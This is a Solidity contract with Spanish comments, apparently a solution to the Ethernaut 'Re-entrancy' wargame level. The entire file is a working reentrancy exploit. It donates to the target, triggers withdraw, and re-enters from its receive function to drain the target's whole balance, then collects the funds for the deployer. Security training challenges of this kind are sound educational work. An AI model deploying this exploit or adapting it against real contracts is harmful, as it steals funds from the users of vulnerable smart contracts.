// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// Ethernaut nivel "Re-entrancy". Compilar y desplegar en Remix (Injected Provider - MetaMask),
/// en la misma red que la instancia del nivel. No forma parte de la pasarela.
interface IReentrance {
    function donate(address to) external payable;
    function withdraw(uint256 amount) external;
}

contract ReentranceAttack {
    IReentrance public immutable target;
    address public immutable owner;
    uint256 public amount;

    constructor(address _target) {
        target = IReentrance(_target);
        owner = msg.sender;
    }

    /// Mandar el mismo valor que tiene la instancia (por ejemplo 0.001 ether).
    function attack() external payable {
        amount = msg.value;
        target.donate{value: msg.value}(address(this)); // queda con saldo = amount
        target.withdraw(amount);                         // dispara la reentrada
    }

    receive() external payable {
        uint256 left = address(target).balance;
        if (left > 0) {
            target.withdraw(left < amount ? left : amount); // vuelve a entrar antes de que descuente
        }
    }

    function collect() external {
        require(msg.sender == owner, "not owner");
        payable(owner).transfer(address(this).balance);
    }
}
